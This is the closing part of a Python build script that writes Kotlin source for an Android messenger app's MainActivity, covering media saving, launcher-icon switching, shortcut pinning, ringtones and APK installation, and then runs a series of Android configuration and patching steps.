            else -> "application/octet-stream"
        }
    }

    private fun saveMediaToDevice(sourcePath: String, fileName: String, mediaType: String): Boolean {
        return try {
            val src = File(sourcePath)
            if (!src.exists()) return false
            val safeName = fileName.replace(Regex("[^a-zA-Z0-9._-]"), "_")
            val mime = guessMimeType(safeName, mediaType)

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val (collection, relPath) = when (mediaType) {
                    "image" -> Pair(
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                        "${Environment.DIRECTORY_PICTURES}/Universal Messenger"
                    )
                    "video" -> Pair(
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                        "${Environment.DIRECTORY_MOVIES}/Universal Messenger"
                    )
                    else -> Pair(
                        MediaStore.Downloads.EXTERNAL_CONTENT_URI,
                        "${Environment.DIRECTORY_DOWNLOADS}/Universal Messenger"
                    )
                }

                val values = ContentValues().apply {
                    put(MediaStore.MediaColumns.DISPLAY_NAME, safeName)
                    put(MediaStore.MediaColumns.MIME_TYPE, mime)
                    put(MediaStore.MediaColumns.RELATIVE_PATH, relPath)
                    put(MediaStore.MediaColumns.IS_PENDING, 1)
                }

                val uri = contentResolver.insert(collection, values) ?: return false
                contentResolver.openOutputStream(uri)?.use { out ->
                    FileInputStream(src).use { input ->
                        input.copyTo(out)
                    }
                } ?: return false

                values.clear()
                values.put(MediaStore.MediaColumns.IS_PENDING, 0)
                contentResolver.update(uri, values, null, null)
                true
            } else {
                @Suppress("DEPRECATION")
                val baseDir = Environment.getExternalStoragePublicDirectory(
                    when (mediaType) {
                        "image" -> Environment.DIRECTORY_PICTURES
                        "video" -> Environment.DIRECTORY_MOVIES
                        else -> Environment.DIRECTORY_DOWNLOADS
                    }
                )
                val targetDir = File(baseDir, "Universal Messenger")
                if (!targetDir.exists()) targetDir.mkdirs()
                val dst = File(targetDir, safeName)
                FileInputStream(src).use { input ->
                    FileOutputStream(dst).use { out ->
                        input.copyTo(out)
                    }
                }
                MediaScannerConnection.scanFile(
                    applicationContext,
                    arrayOf(dst.absolutePath),
                    arrayOf(mime),
                    null
                )
                true
            }
        } catch (_: Exception) {
            false
        }
    }

    private fun switchLauncherIcon(type: String): Boolean {
        val cleaned = type.lowercase().replace(Regex("[^a-z]"), "")
        if (cleaned == "custom") {
            return true
        }
        val key = when {
            ICON_ALIASES.containsKey(cleaned) -> cleaned
            cleaned.contains("play") -> "playstore"
            cleaned.contains("gpt") || cleaned.contains("chat") -> "chatgpt"
            cleaned.contains("google") -> "google"
            cleaned.contains("aqua") -> "aqua"
            cleaned.contains("dark") -> "dark"
            cleaned.contains("sunset") -> "sunset"
            else -> "default"
        }
        val targetClass = ICON_ALIASES[key] ?: ICON_ALIASES["default"]!!
        return try {
            val pm = applicationContext.packageManager
            val pkg = applicationContext.packageName
            val targetComp = ComponentName(pkg, targetClass)

            pm.setComponentEnabledSetting(
                targetComp,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )

            val others = ICON_ALIASES.values.filter { it != targetClass }
            others.forEachIndexed { index, aliasClass ->
                val isLast = index == others.lastIndex
                pm.setComponentEnabledSetting(
                    ComponentName(pkg, aliasClass),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    if (isLast) 0 else PackageManager.DONT_KILL_APP
                )
            }
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun pinCustomHomeShortcut(path: String, label: String): Boolean {
        return try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return false
            val file = File(path)
            if (!file.exists()) return false

            val shortcutManager = getSystemService(ShortcutManager::class.java) ?: return false
            if (!shortcutManager.isRequestPinShortcutSupported) return false

            val rawBitmap = BitmapFactory.decodeFile(file.absolutePath) ?: return false
            val scaled = Bitmap.createScaledBitmap(rawBitmap, 192, 192, true)

            val launchIntent = Intent(this, MainActivity::class.java).apply {
                action = Intent.ACTION_MAIN
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }

            val shortcut = ShortcutInfo.Builder(this, "custom_icon_${System.currentTimeMillis()}")
                .setShortLabel(label)
                .setLongLabel(label)
                .setIcon(Icon.createWithBitmap(scaled))
                .setIntent(launchIntent)
                .build()

            shortcutManager.requestPinShortcut(shortcut, null)
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun extractFilePath(rawArgs: Any?, pathArg: String?, filePathArg: String?): String? {
        return pathArg ?: filePathArg ?: (rawArgs as? String)
    }

    private fun requestBatteryOptimizationExemption(): Boolean {
        return try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                    val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                        data = Uri.parse("package:$packageName")
                    }
                    startActivity(intent)
                }
            }
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun checkNetworkConnected(): Boolean {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val network = cm.activeNetwork ?: return false
            val caps = cm.getNetworkCapabilities(network) ?: return false
            return caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET) &&
                (caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) ||
                    caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) ||
                    caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) ||
                    caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN))
        }
        @Suppress("DEPRECATION")
        val info = cm.activeNetworkInfo
        @Suppress("DEPRECATION")
        return info != null && info.isConnected
    }

    private fun startRingtone(): Boolean {
        return try {
            stopActiveRingtoneStatic()
            val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE)
            val ringtone = RingtoneManager.getRingtone(applicationContext, uri)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                ringtone.isLooping = true
                ringtone.audioAttributes = AudioAttributes.Builder()
                    .setUsage(AudioAttributes.USAGE_NOTIFICATION_RINGTONE)
                    .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                    .build()
            }
            ringtone.play()
            sharedActiveRingtone = ringtone
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun playNotificationSound(): Boolean {
        return try {
            val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION)
            val ringtone = RingtoneManager.getRingtone(applicationContext, uri)
            ringtone.play()
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun installApkFile(path: String, result: MethodChannel.Result) {
        try {
            val file = File(path)
            if (!file.exists()) {
                result.error("FILE_NOT_FOUND", "APK file not found: $path", null)
                return
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O &&
                !packageManager.canRequestPackageInstalls()
            ) {
                val permIntent = Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivity(permIntent)
                result.success("PERMISSION_REQUIRED")
                return
            }

            val apkUri = FileProvider.getUriForFile(
                this,
                "${applicationContext.packageName}.fileprovider",
                file
            )
            val installIntent = Intent(Intent.ACTION_VIEW).apply {
                setDataAndType(apkUri, "application/vnd.android.package-archive")
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
            }
            startActivity(installIntent)
            result.success("STARTED")
        } catch (e: Exception) {
            result.error("INSTALL_ERROR", e.message, null)
        }
    }

    override fun onDestroy() {
        stopActiveRingtoneStatic()
        setCallAudioMode(false)
        stopScreenCaptureServicesStatic(applicationContext)
        clearCallNotificationsStatic(applicationContext)
        if (isFinishing) {
            try {
                stopService(Intent(this, CallTaskCleanupService::class.java))
            } catch (_: Exception) {
            }
        }
        super.onDestroy()
    }
}
"""
    (kt_dir / "MainActivity.kt").write_text(kt_content, encoding="utf-8")
    log("Wrote MainActivity.kt with Background FileAccessKeepAliveService, Thumbnails & Recents")


def main() -> None:
    if not ANDROID_DIR.is_dir():
        log("ERROR: android/ directory not found. Run 'flutter create' first.")
        sys.exit(1)

    app_id = resolve_application_id()
    patch_all_plugins()
    configure_gradle_properties()
    configure_settings_gradle()
    configure_release_key_properties()
    write_app_build_gradle_kts(app_id)
    copy_google_services()
    write_file_paths_xml()
    write_black_launch_background()
    write_launcher_icon_resources()
    write_android_manifest()
    write_call_task_cleanup_service_kt()
    write_storage_scanner_kt()
    write_file_access_keep_alive_service_kt()
    write_main_activity_kt()
    log("Android configuration and plugin patching completed successfully.")


if __name__ == "__main__":
    main()
